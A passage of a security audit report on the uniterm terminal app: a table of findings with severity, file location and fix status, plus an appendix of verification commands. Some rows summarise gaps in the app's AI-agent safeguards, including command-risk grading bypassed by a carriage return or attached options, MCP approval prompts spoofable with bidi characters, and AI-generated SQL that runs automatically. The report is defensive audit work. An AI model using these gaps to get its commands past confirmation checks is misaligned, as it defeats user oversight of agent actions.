| F-979ac79a5f | 中 | `frontend/src/components/BaseTerminal.vue:771` | OS file-drop path is written into the local shell stream unquoted and without the multi-line paste confirmation | 已修复 | 0367dd9e | 按shell引用+剥离控制字符 |
| X-503a02cd66 | 中 | `frontend/src/components/BaseTerminal.vue:1815` | Password-offer trust is decided from terminal screen text the remote host can forge | 未开始 | | |
| F-0c4d484448 | 中 | `frontend/src/components/BrowserTabContent.vue:314` | Popup handoff ships the proxied page's localStorage/sessionStorage to any cross-origin target the page names | 已修复 | 9e0afe9f | 跨源弹窗不再传storage |
| X-0d2bb3f526 | 中 | `frontend/src/components/ConnectionContextMenu.vue:210` | Stored web-connection host is handed to the OS URI handler with no scheme allow-list, unlike the in-app launcher | 已修复 | 0367dd9e | 仅允许http(s) |
| F-e2a213fe1d | 中 | `frontend/src/components/ConnectionForm.vue:1435` | Embedded-browser ("web") connections disable upstream TLS certificate verification by default | 已修复 | 0367dd9e | 默认关闭skipVerify |
| X-9d3889936a | 中 | `frontend/src/components/FileEditorDialog.vue:460` | File editor dialog is not bound to the session that opened it | 已修复 | 9e0afe9f | 记录owner session |
| F-d73170874c | 中 | `frontend/src/components/FileSidebar.vue:528` | Remote-supplied file name typed unescaped into a live PTY by "Copy path to terminal" | 已修复 | 0367dd9e | 同一引用工具 |
| F-7619024f71 | 中 | `frontend/src/components/FileSidebar.vue:703` | A late-resolving SFTP listing is cached and displayed under the newly active connection | 已修复 | 9e0afe9f | 按会话校验列表归属 |
| F-a6c26db363 | 中 | `frontend/src/components/firewall/FirewallTabContent.vue:311` | In-flight firewall probe/rule listing from a previously selected host is stored as the newly selected connection's rules | 已修复 | 9e0afe9f | 按选中连接代次校验 |
| F-510226438a | 中 | `frontend/src/components/ImageTransferDialog.vue:70` | Registry pull/push dialog enables TLS verification bypass by default | 已修复 | 0367dd9e | 默认关闭skipVerify |
| F-43902a8a88 | 中 | `frontend/src/components/localsrv/LocalServices.vue:257` | Local FTP service defaults to anonymous access, publishing the chosen directory to every LAN host without credentials | 已修复 | 0367dd9e | 匿名FTP默认关闭 |
| F-e2866f2af5 | 中 | `frontend/src/components/MCPApprovalDialog.vue:21` | MCP approval prompt renders attacker-chosen command text without stripping bidi and control characters | 已修复 | 8e8df499 | 剥离bidi/控制字符 |
| F-e521c1fbef | 中 | `frontend/src/components/MCPApprovalDialog.vue:97` | Approval dialog answers a second queued MCP request on a repeated click | 已修复 | 8e8df499 | 按请求id锁定答复 |
| F-87ca6d8257 | 中 | `frontend/src/components/RegistryLoginDialog.vue:57` | Registry login skips TLS verification by default, sending the registry password over an unverified connection | 已修复 | 0367dd9e | 默认关闭skipVerify |
| F-0cc4b7894e | 中 | `frontend/src/services/agent.ts:161` | A carriage return is not a separator in the risk splitter, so a second command behind it is graded read | 已修复 | 4c27f45f | CR加入分隔符 |
| X-78a7338e29 | 中 | `frontend/src/services/agent.ts:571` | Attached short write options are not recognised by the read-only allowlist, so `sort -oFILE` grades read | 已修复 | 4c27f45f | 前端粘连短选项 |
| X-a610341e66 | 中 | `frontend/src/services/agent.ts:1591` | capture_terminal tail_lines has no maximum and becomes a Go slice capacity, so one model-chosen integer kills the backend | 已修复 | 9e0afe9f | 前后端均钳制1万行 |
| X-00bff559c4 | 中 | `frontend/src/services/batchExecute.ts:375` | Batch-result CSV export writes remote terminal output and error text into spreadsheet formula cells without neutralisation | 已修复 | 0367dd9e | CSV公式中和 |
| X-0d2df18101 | 中 | `frontend/src/services/localRisk.ts:297` | Read-class command copied from untrusted output runs without confirmation when the output line also contains the just-run command | 未开始 | | |
| X-ebe2f1e523 | 中 | `frontend/src/services/zmodemService.ts:521` | Remote ZMODEM offer is written into the configured download directory with no operator approval | 未开始 | | |
| F-615452d31a | 中 | `server_web_extension.go:255` | /api/web routes are unauthenticated when UNITERM_WORKER_TOKEN is unset | 未开始 | | |
| X-5c68d71f55 | 低 | `.github/workflows/security.yml:50` | Shipped Android libraries are outside every standing dependency scan and outside dependabot | 未开始 | | |
| X-19adcb8c7d | 低 | `app_mcp.go:199` | MCP token scope is never written, so every token minted by the app carries full exec and files capability | 已修复 | 94609ffe | 建token即写scope(默认readonly) |
| X-cf669ff108 | 低 | `app_remote_desktop.go:151` | RDP clipboard file push has no aggregate size cap, so a hostile session fills the local disk | 未开始 | | |
| X-bc81d00b30 | 低 | `app_terminal.go:1628` | Session-log directory is created world-traversable and never tightened, so log file names leak connection and host names to other local users | 未开始 | | |
| X-42fa1440c1 | 低 | `app.go:4531` | TestConnection reads a renderer-named kubeconfig from an ungranted local path, unlike K8sListContexts/K8sConnect | 未开始 | | |
| F-7655eddc4f | 低 | `backend/ai/copilot/manager.go:105` | Device-code `verification_uri` from the remote response is handed to the system browser opener without any scheme or host check | 未开始 | | |
| F-f8f62403b7 | 低 | `backend/ai/copilot/manager.go:124` | The pending sign-in cap is checked and released before the device code is stored, so concurrent `BeginSignIn` calls exceed `maxPendingLogins` | 未开始 | | |
| F-7e3603892d | 低 | `backend/ai/copilot/token.go:41` | Copilot bearer token and inference requests go to the host named by the token response's `api` field, with no scheme or host check | 未开始 | | |
| X-64956e1dcb | 低 | `backend/ai/copilot/token.go:112` | Copilot bearer cache outlives account removal: a cache hit never re-checks that the account record still exists, and an in-flight exchange re-inserts the token | 未开始 | | |
| F-ef6993e478 | 低 | `backend/ai/mcp/job.go:604` | Finished foreground jobs are retained for the TTL with no cap on their number, so repeated read-class calls grow backend memory without bound | 未开始 | | |
| F-b75d0e1fc0 | 低 | `backend/ai/mcp/server.go:578` | authMiddleware accepts a token from the stale in-memory map when the file-backed resolver denies it | 未开始 | | |
| F-b024d11bab | 低 | `backend/ai/mcp/tools.go:58` | Output-polling tools are registered without the token scope check their siblings have | 未开始 | | |
| F-c2e2223aab | 低 | `backend/ai/siwc/manager.go:137` | ChatGPT sign-in loopback callback consumes its single slot on the first request from any local process and checks no Host header | 未开始 | | |
| X-6079aeccd2 | 低 | `backend/ai/siwc/manager.go:464` | ChatGPT sign-out does not take the per-account refresh lock, so an in-flight refresh restores revoked credentials and rotates away the token that was revoked | 未开始 | | |
| X-b42968ac6d | 低 | `backend/container/parse.go:250` | Container list from the runtime is parsed and rendered with no count or byte bound | 未开始 | | |
| F-6722f709c5 | 低 | `backend/container/runner_ssh.go:137` | SSH raw stream reads the stderr buffer while the drain goroutine may still write to it | 未开始 | | |
| F-960b7c4c5b | 低 | `backend/container/runner_ssh.go:199` | Container CLI output is collected without any size cap | 未开始 | | |
| X-6ab43adedb | 低 | `backend/credentials/store.go:183` | Credential Setup adopts a surviving keychain entry without checking it opens the stored ciphertext, so a mode change silently rebinds the vault key | 未开始 | | |
| F-c037ad9e8b | 低 | `backend/credentials/store.go:490` | Vault key check treats any `enc:v1:` string in a wired config file as vault ciphertext, so one hostile import field makes the vault look undecryptable | 未开始 | | |
| F-80b4e1e25a | 低 | `backend/database/engine.go:316` | Metadata probes scan every row the server sends with no row cap | 未开始 | | |
| F-ddc1af6cdc | 低 | `backend/database/postgres_schema_cache.go:48` | Postgres schema cache is never swept and keeps entries for closed connection pools | 未开始 | | |
| X-4eb5e7b2eb | 低 | `backend/database/provider_clickhouse.go:432` | ClickHouse DDL runs on bare db.Exec with no DB-11 deadline and the contract test omits clickhouse, dm and gbase8s | 未开始 | | |
| F-48baa49810 | 低 | `backend/database/provider_postgres.go:1014` | Table export reads every row of a server-controlled result set into one in-memory string with no row or size cap | 未开始 | | |
| X-6f03b23826 | 低 | `backend/importer/mremoteng.go:119` | mRemoteNG import runs one PBKDF2 at up to a million iterations per distinct Password value with no cap on node count, so a bounded file buys unbounded CPU in th | 未开始 | | |
| F-8e6458811e | 低 | `backend/importer/navicat.go:59` | Navicat, DBeaver and FinalShell parsers read their sources with unbounded os.ReadFile, bypassing the 64 MiB import cap | 未开始 | | |
| F-d02a85bab1 | 低 | `backend/importer/redb.go:140` | redb B+tree walk has no cycle detection or page-visit bound, so a small .nya payload hangs the importer | 未开始 | | |
| F-5570a79431 | 低 | `backend/k8s/exec.go:74` | Exec WebSocket dial and stdin writes carry no timeout, so a stalled apiserver hangs the caller for good | 未开始 | | |
| F-dab9057a57 | 低 | `backend/localsrv/nfs.go:33` | NFS listener serves every LAN peer with auth.Null and stores writes in process memory without a quota | 未开始 | | |
| F-f7418af6c2 | 低 | `backend/localsrv/s3.go:649` | S3 DeleteObjects reads the whole request body into memory without a size limit | 未开始 | | |
| F-11cd6ff40f | 低 | `backend/localsrv/ssh.go:142` | SSH handshake has no deadline and the listener accepts an unbounded number of connections | 未开始 | | |
| F-0582c7aec0 | 低 | `backend/localsrv/tftp.go:270` | TFTP read path answers an unverified source with five full-size blocks, giving a reflection amplifier | 未开始 | | |
| F-f5b9a2ad37 | 低 | `backend/localsrv/tftp.go:392` | TFTP upload has no size limit, so one peer can fill the operator's disk | 未开始 | | |
| F-58886b1d87 | 低 | `backend/netscan/manager.go:40` | No aggregate cap or per-caller quota on running scans in the shared worker | 未开始 | | |
| F-3d0523871c | 低 | `backend/netscan/portscan.go:47` | StartPortScan accepts any host string, so each probe re-resolves the name on the worker | 未开始 | | |
| F-b91093c923 | 低 | `backend/packetcap/daemon_darwin.go:145` | macOS elevated capture daemon decodes frames without the panic guard its Linux and Windows siblings have | 未开始 | | |
| F-3eca87f6c1 | 低 | `backend/packetcap/daemon_darwin.go:231` | macOS capture daemon channel is a predictable /tmp unix socket whose first connector is accepted as the elevated daemon | 未开始 | | |
| F-9221d8d8a9 | 低 | `backend/platform/fonts_ttf.go:34` | parseFont reads the table directory of a truncated font file without a length check and panics the backend | 未开始 | | |
| F-de2d91e144 | 低 | `backend/recorder/recorder.go:94` | Records directory falls back to the shared temp directory without an ownership check | 未开始 | | |
| F-73c40f998b | 低 | `backend/recorder/recorder.go:198` | Terminal recordings grow without any size bound and are replayed whole | 未开始 | | |
| X-97457ae975 | 低 | `backend/recorder/recorder.go:314` | RecorderGetContent reads the whole cast file into memory with no size cap | 未开始 | | |
| F-fbd3d8b955 | 低 | `backend/session/container_file_session.go:739` | Container file content is read into memory with no size limit | 未开始 | | |
| X-804c8bdc18 | 低 | `backend/session/desktop_probe.go:151` | RDP connection test passes the post-tunnel loopback address to the pin helper, so the probe still skips certificate pinning and SNI for a jump-host connection | 已修复 | d151cbaf | 探测用隧道前目标 |
| F-ae3ae0b175 | 低 | `backend/session/kerberos.go:103` | Exported Kerberos credential cache is created by an external binary at a temp path this process no longer owns | 未开始 | | |
| F-5a775cd1cb | 低 | `backend/session/local_admin_windows.go:142` | Elevated admin-shell broker pipe accepts any same-user client; the app never checks that the connected process is the broker it launched | 未开始 | | |
| F-fc05ba1390 | 低 | `backend/session/local_ops.go:188` | Local-pane file read (SftpLocalGetContent) has no size cap, unlike every sibling editor read | 未开始 | | |
| X-f5be3234c0 | 低 | `backend/session/local_session_windows.go:382` | A Disconnect that lands while the UAC broker is starting leaves the elevated shell running and untracked | 未开始 | | |
| F-f0bcb0779f | 低 | `backend/session/mcp_exec.go:182` | MCP command registry keeps every finished command's output for 10 minutes with no cap on entries | 未开始 | | |
| F-89c4c609d1 | 低 | `backend/session/output_log.go:58` | Session log pipeline retains an unterminated escape sequence and an unterminated line with no size cap | 未开始 | | |
| F-c671d802ff | 低 | `backend/session/ppk.go:245` | PPK Argon2 ceilings let an untrusted key file force a 1 GiB, 16-pass key derivation | 未开始 | | |
| X-bd19015c0e | 低 | `backend/session/rdp_session.go:102` | A second Connect on a remote-desktop session orphans its proxy, so the old session-proxy token can never be revoked | 未开始 | | |
| F-36354939ff | 低 | `backend/session/redis_session.go:713` | Uncapped Redis reads let a hostile server drive unbounded memory in the backend | 未开始 | | |
| F-1819568034 | 低 | `backend/session/s3_session.go:1325` | S3 ranged download follows redirects from the endpoint to arbitrary URLs | 未开始 | | |
| F-77f955274b | 低 | `backend/session/scp_session.go:960` | SCP tree download writes each file directly under its final name instead of staging through .part | 未开始 | | |
| F-1891c98281 | 低 | `backend/session/sftp_session.go:1436` | Recursive SFTP download pre-walks the whole remote tree with no depth, count or time bound | 已修复 | 2defe303 | 同上 |
| F-6e2c59c929 | 低 | `backend/session/smb_session.go:885` | SMB directory-size walk recurses on server-controlled listings with no depth or cycle limit | 已修复 | 2defe303 | 同上 |
| X-00fbe152ca | 低 | `backend/session/tunnel_forward.go:537` | Upstream SOCKS5 negotiation for the first SSH hop has no deadline or cancel-close in this repository, so a hostile proxy stalls WebProxyStart indefinitely | 已修复 | ca9c6ee0 | 协商期连接带30s截止 |
| F-3fc1bf9c06 | 低 | `backend/session/tunnel_forward.go:602` | Tunnel accept loop and pipe bound neither concurrent connections nor connection lifetime | 已修复 | d0efb993 | 并发对上限128 |
| F-b13ea548b8 | 低 | `backend/session/tunnel_forward.go:834` | No limit on failed SOCKS5 username/password attempts on an exposed dynamic tunnel | 已修复 | d0efb993 | per-peer失败计数(共享guard) |
| F-788caa935a | 低 | `backend/session/webdav_session.go:580` | WebDAV recursive download follows the server's directory tree with no depth or cycle bound | 已修复 | 2defe303 | 同上 |
| F-9f3f34b004 | 低 | `backend/store/filestore.go:94` | Credential reset silently skips a legacy array-shaped connections.json, leaving its secrets on disk | 未开始 | | |
| X-b20f57a13f | 低 | `backend/store/skills_store.go:966` | A skill bundle import replaces a same-named skill even when it is locked, with no collision check | 未开始 | | |
| F-6a36f642c6 | 低 | `backend/store/terminal_history_store.go:113` | Terminal history cap is applied after a quadratic dedup over the caller-supplied entry list | 未开始 | | |
| F-95fcf64653 | 低 | `backend/sync/snapshot.go:62` | Manifest and blob reads from the sync remote have no size limit before allocation and staging write | 未开始 | | |
| F-4030a858e8 | 低 | `backend/sync/snapshot.go:106` | Snapshot sync takes the ciphertext AAD format version from the untrusted remote, so the remote can re-enable the legacy nil-AAD decrypt path | 未开始 | | |
| F-98bd4afaeb | 低 | `backend/sync/webdav.go:66` | WebDAV sync fetch has no size bound: a hostile sync remote can exhaust backend memory or disk | 未开始 | | |
| F-39dd640972 | 低 | `backend/update/checker.go:379` | Release metadata and checksums responses are buffered with no size cap | 未开始 | | |
| F-85722327ec | 低 | `backend/webproxy/webproxy.go:261` | Loopback web proxy server has no read-header or idle timeout and no accept bound | 未开始 | | |
| F-0f7016961b | 低 | `build/android/app/src/main/java/com/wails/app/WailsBridge.java:383` | Clipboard writes are unmarked, so copied session text is readable by other apps and clipboard sync | 未开始 | | |
| F-a5b82c8723 | 低 | `build/android/app/src/main/res/xml/data_extraction_rules.xml:7` | Android backup/data-extraction rules exclude only the vault key file, so session recordings and the connection store are uploaded to cloud backup and device tra | 未开始 | | |
| F-4fc1750143 | 低 | `build/android/gradle/wrapper/gradle-wrapper.properties:3` | Gradle wrapper distribution is downloaded without a checksum, so the build toolchain is unverified | 未开始 | | |
| F-68f777648a | 低 | `build/signcmd/main.go:9` | The documented CI recipe writes the release signing private key to `key.hex` in the working directory and never removes it | 未开始 | | |
| X-a926313606 | 低 | `cmd/uniterm-gateway/main.go:1120` | Login lockout is keyed only on the client-supplied username, so an unauthenticated third party can keep a named tenant locked out | 未开始 | | |
| F-dfeba6336b | 低 | `cmd/uniterm-gateway/main.go:1165` | Login answers faster for unknown or disabled usernames, revealing which accounts exist | 未开始 | | |
| F-c39292264b | 低 | `frontend/src/components/DBObjectList.vue:203` | Database object list materializes the whole server-supplied table list, defeating the paged API | 未开始 | | |
| F-a486002974 | 低 | `frontend/src/components/DBQueryEditor.vue:593` | CSV/TXT export writes remote row values as spreadsheet formulas (no formula neutralization) | 已修复 | 0367dd9e | CSV公式中和 |
| F-aaacce5e11 | 低 | `frontend/src/components/DBQueryEditor.vue:746` | Data-tab activation auto-executes whatever SQL the editor holds, including AI-generated SQL | 未开始 | | |
| F-b0f36aafcb | 低 | `frontend/src/components/DBTabContent.vue:521` | Peer-supplied table name is written unsanitised into the line-oriented app log by diagnostic LogMessage calls | 未开始 | | |
| F-76e55371b7 | 低 | `frontend/src/components/DBTreePanel.vue:437` | Server-supplied table total is used as an array size and loop bound without any cap | 未开始 | | |
| X-866b76c1c9 | 低 | `frontend/src/components/EncryptionModeDialog.vue:64` | Server-mode probe failure switches the credential vault to keychain mode | 未开始 | | |
| F-01c62c8abf | 低 | `frontend/src/components/FileEditorDialog.vue:367` | Editor dialog decodes remote file content with no size bound | 未开始 | | |
| F-e4dcdccea5 | 低 | `frontend/src/components/FileList.vue:860` | Remote file names reach a live terminal as input without control-character neutralization | 已修复 | 0367dd9e | 同一引用工具 |
| F-559b136e01 | 低 | `frontend/src/components/netscan/NetworkScanTabContent.vue:664` | Scan-result CSV export writes a reverse-DNS hostname into spreadsheet formula cells without neutralisation | 已修复 | 0367dd9e | CSV公式中和 |
| F-d9d6ef8953 | 低 | `frontend/src/components/packetcap/PacketCaptureTabContent.vue:551` | Packet buffer is bounded by packet count only, so captured frame payloads can grow the renderer to hundreds of MB | 未开始 | | |
| F-131e41aab7 | 低 | `frontend/src/components/SkillCreateDialog.vue:180` | Imported SKILL.md is read and stored with no size bound, past the 256 KiB skill-file limit | 未开始 | | |
| F-b31d848633 | 低 | `frontend/src/components/TerminalPlayer.vue:135` | Cast-file header size and event fields reach the xterm buffer unchecked in the recording player | 未开始 | | |
| F-a294780cda | 低 | `frontend/src/composables/itermcolorsParser.ts:57` | Quadratic regex in the iTerm2 theme parser hangs the renderer on a crafted .itermcolors file | 未开始 | | |
| X-7f0ed7efc3 | 低 | `frontend/src/composables/savedWorkspace.ts:181` | Saved workspace layout tree is walked recursively with no depth or node bound | 未开始 | | |
| F-1e3e15bb79 | 低 | `frontend/src/composables/tabSnapshot.ts:157` | Tab-snapshot restore launches an arbitrary shellPath from unvalidated on-disk state | 未开始 | | |
| F-251a1a8353 | 低 | `frontend/src/composables/useDbSqlHistory.ts:31` | SQL query history persists indefinitely in localStorage, readable by any origin script after the session ends | 未开始 | | |
| F-a201029759 | 低 | `frontend/src/composables/useFilePanel.ts:689` | Download overwrite prompt compares remote names case- and normalization-sensitively, so a clash is missed | 未开始 | | |
| X-44e5e0d9ae | 低 | `frontend/src/composables/useFilePanel.ts:997` | Shared SFTP listing helper applies a result to whichever session is current, because its version guard is never advanced by a session change | 未开始 | | |
| F-eeb2f52d1e | 低 | `frontend/src/composables/useSuggestions.ts:369` | A late AI reply forces the suggestion selection onto the model's command | 未开始 | | |
| F-3f744f7fc6 | 低 | `frontend/src/services/agent.ts:1589` | Read-class tools never consult the confirmation policy, so confirm_all does not gate terminal capture | 未开始 | | |
| X-8a1601d2d8 | 低 | `frontend/src/services/agent.ts:1866` | read_skill_file loads a disabled or non-model-invocable skill's files into the model context | 未开始 | | |
| F-f98ec4cca5 | 低 | `frontend/src/services/batchExecute.ts:228` | Batch execute waits for the shell with no deadline and ignores cancel, so one stalled host pins the run and leaks its session | 未开始 | | |
| F-7875ad49c1 | 低 | `frontend/src/services/localRisk.ts:297` | Provenance window exempts any output line that merely contains the command the agent just ran | 未开始 | | |
| F-1f5a74ebc1 | 低 | `frontend/src/services/localRisk.ts:302` | Untrusted-output buffer is a 64 KB FIFO that attacker output volume can flush | 未开始 | | |
| X-cb2c77f504 | 低 | `frontend/src/services/propertiesPreview.ts:6` | ConfigMap properties preview runs an unbounded quadratic unicode-escape regex over cluster-supplied values | 未开始 | | |
| F-f8f8549a9f | 低 | `frontend/src/services/terminalManager.ts:406` | Remote-triggered OSC 52 clipboard approval prompt has no rate limit and no de-duplication | 未开始 | | |
| X-143644141d | 低 | `frontend/src/services/webSftpBridge.ts:294` | openExternalUrl forwards any caller-supplied URI to the OS handler with no scheme allow-list | 未开始 | | |
| F-597866ca1d | 低 | `frontend/src/services/zmodemService.ts:807` | ZMODEM receive writes remote bytes with no cap on file size, session total, or number of files | 未开始 | | |
| X-48e6d79c76 | 低 | `frontend/src/services/zmodemService.ts:955` | ZMODEM offer filename reaches the overwrite confirmation and the download target with control characters and bidi overrides intact | 未开始 | | |
| F-5df527c080 | 低 | `frontend/src/stores/batchStore.ts:73` | Quadratic ANSI-stripping regex applied to remote terminal output (ReDoS) in batchStore | 未开始 | | |
| F-e3e8f6629a | 低 | `frontend/src/stores/k8sStore.ts:150` | Kubernetes watch events are stored without any item or rate bound, unlike the paged list path | 未开始 | | |
| F-2980049949 | 低 | `frontend/src/stores/skillStore.ts:160` | Agent skill save decides overwrite-vs-create from a renderer cache that can be empty or stale, while the backend create path overwrites an existing (even locked | 未开始 | | |
| F-5da0364e98 | 低 | `frontend/src/utils/dcsReassembler.ts:115` | Unbounded recursion per DCS sequence lets remote terminal output exhaust the renderer stack | 未开始 | | |
| F-f929bc9bed | 低 | `frontend/src/utils/markdown.ts:261` | Unvalidated footnote placeholder index throws inside renderMarkdownHtml | 未开始 | | |
| F-8c3cf667de | 低 | `frontend/src/utils/shellLabel.ts:17` | Unbounded recursion in getShellLabel on an imported shellPath chain of admin:// prefixes | 未开始 | | |
| X-f54312cbe6 | 低 | `frontend/src/utils/vncDisplays.ts:139` | VNC framebuffer geometry from the server reaches the canvas back-buffer with no clamp | 未开始 | | |

---

## 10. 附录：验证命令与数据来源

### 10.1 全量闸门（每次提交前）

```bash
# 后端
go build ./... && go vet ./...
go test ./...
go test -short ./...            # 快速回路（跳过真实 git / 网络 / shell 用例）

# 前端（类型错误必须为 0）
cd frontend && npm run typecheck
cd frontend && npx vitest run
cd frontend && npm run build

# 依赖
govulncheck ./...
cd frontend && npm audit --omit=dev
```

> 注：本仓库的 `.githooks/pre-commit` 与 CI 的 `Frontend typecheck` job 会强制类型检查；不得绕过。

### 10.2 数据来源

| 文件 | 内容 |
|---|---|
| `C:/Users/songl/security-audit-skill/uniterm/run-1/FINAL-REPORT.md` | 机器生成的完整报告（含原语、owner 事实、驳回清单） |
| `C:/Users/songl/security-audit-skill/uniterm/run-1/final.json` | 与上表同源的机读数据 |
| `C:/Users/songl/security-audit-skill/uniterm/run-1/report/findings.json` | 单元审查合并结果 + 二次核查裁决 + baseline |
| `C:/Users/songl/security-audit-skill/uniterm/run-1/deps/deps.md` | 依赖检查（OSV 17 条公告及分诊） |
| `D:/exp/uniterm/THREAT-MODEL.md` | 威胁模型原文（已并入 §1） |
| `docs/dev/2026-10-18-security-audit-findings.md` | 上一轮审查（12 项，已全部修复）；§0 加固清单仍有效 |

### 10.3 历史审查文档对照

上一轮（2026-10-18，基线 `1e358761`）修复了 F-01…F-12。本轮发现的**同族问题**说明上一轮的修复未覆盖全部变体，重点看 §2.1 的根因族：命令风险分级（上一轮 F-02）、文件授权（上一轮 F-04）、密钥打码（与上一轮 F-09 同族）三族**仍然存在**，且都是「同一控制有多份实现、只修了一份」的形态。改任意一份时必须全文检索同名函数，确认没有第二个实现。
